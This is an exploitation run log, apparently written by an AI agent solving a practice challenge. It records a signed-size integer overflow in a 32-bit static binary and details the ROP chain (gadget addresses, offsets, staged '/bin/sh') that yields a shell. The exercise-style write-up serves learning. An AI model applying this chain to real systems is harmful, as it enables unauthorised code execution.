# Run Log: intovf_rop

- **started_at**: `1797385329.055797643`
- **shell_at**: `1797385497.114341733` (timestamp printed by the spawned `/bin/sh` running `date +%s.%N`)

## Exact `id` output

```
uid=1000(r1muru) gid=1000(r1muru) groups=1000(r1muru),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),106(docker)
```

## Approach and values used

1. **Recon (`file`, `readelf`, `nm`, `strings`, `objdump`)**
   - `./intovf_rop`: ELF 32-bit i386, statically linked, non-PIE (`EXEC`), not stripped, NX enabled (`GNU_STACK RW`).
   - `main()` calls `vuln()`.
   - `vuln()` reads a signed 32-bit size via `scanf("%d")` at `[ebp-0x4c]`, rejects only values `> 0x40`, then calls `read(0, [ebp-0x48], size)`. A negative size (e.g. `-1`) passes the signed check and becomes a huge unsigned size in `read`, causing a stack overflow.
   - Buffer `[ebp-0x48]` to saved return address is `0x4c` (76) bytes; saved `ebx` at offset 68, saved `ebp` at 72, return address at 76. No stack canary in `vuln()`.

2. **RAG consultation**
   - Queried `python3 rag/query.py "32-bit ELF buffer overflow ret2libc ROP integer overflow exploit" 5`
   - Queried `python3 rag/query.py "static 32-bit binary ROP ret2syscall int 0x80 gadget eax ebx ecx edx execve /bin/sh" 5`
   - Used the x86 32-bit `int 0x80` syscall guidance (`eax=11`, `ebx=path`, `ecx=argv`, `edx=envp`).

3. **Gadgets found with ROPgadget / objdump**
   - `int 0x80` @ `0x08049f22`
   - `pop eax ; ret` @ `0x08054964`
   - `pop ebx ; ret` @ `0x0804901e`
   - `pop ecx ; add al, 0xf6 ; ret` @ `0x08061a83`
   - `pop edx ; pop ebx ; pop esi ; ret` @ `0x0806359e`
   - `pop eax ; pop ebx ; pop esi ; pop edi ; ret` @ `0x0808991a`
   - `read` @ `0x080691c0`
   - Writable `.bss` target: `0x08106c00`

4. **ROP chain (`exploit.py`)**
   - Send size `-1`.
   - Overflow with 76-byte padding, then:
     - `read(0, BSS, 16)` via a `ret`-to-`read` cdecl call, returning to the 4-pop gadget to consume its arguments.
     - `pop ecx` -> `BSS+8` (argv), `pop edx; pop ebx; pop esi` -> `edx=0`, `ebx=BSS`, `esi=0`.
     - `pop eax` -> `11`, then `int 0x80` (`execve("/bin/sh", argv, NULL)`).
   - Stage 2 writes `"/bin/sh\0" + p32(BSS) + p32(0)` into `.bss`.
   - Send `date +%s.%N; id` to the shell and capture output.

## Failed attempts / notes

- First exploit run produced only the program's `Done` message and no shell output.
- `strace` was not installed, so I verified the chain under `gdb -batch` using a FIFO feeder; the ROP chain successfully exec'd `/usr/bin/dash` and printed `id`.
- The failure was a synchronization issue: the original script used fixed `recv(timeout=0.3)` waits instead of waiting for the prompts. Updated `exploit.py` to use `recvuntil(b"Length: ")`, `recvuntil(b"Data: ")`, and `recvuntil(b"Done")` before sending the stage payload, after which the exploit succeeded reproducibly.
- Initially assumed `/bin/sh` might already exist in the static binary; `grep -aob '/bin/sh'` found none, so the chain stages it into `.bss` with a second `read`.
- `pop ecx ; ret` alone was not available; used the misaligned gadget `pop ecx ; add al, 0xf6 ; ret`, ordering it before `pop eax` so the `add al` side effect is overwritten.
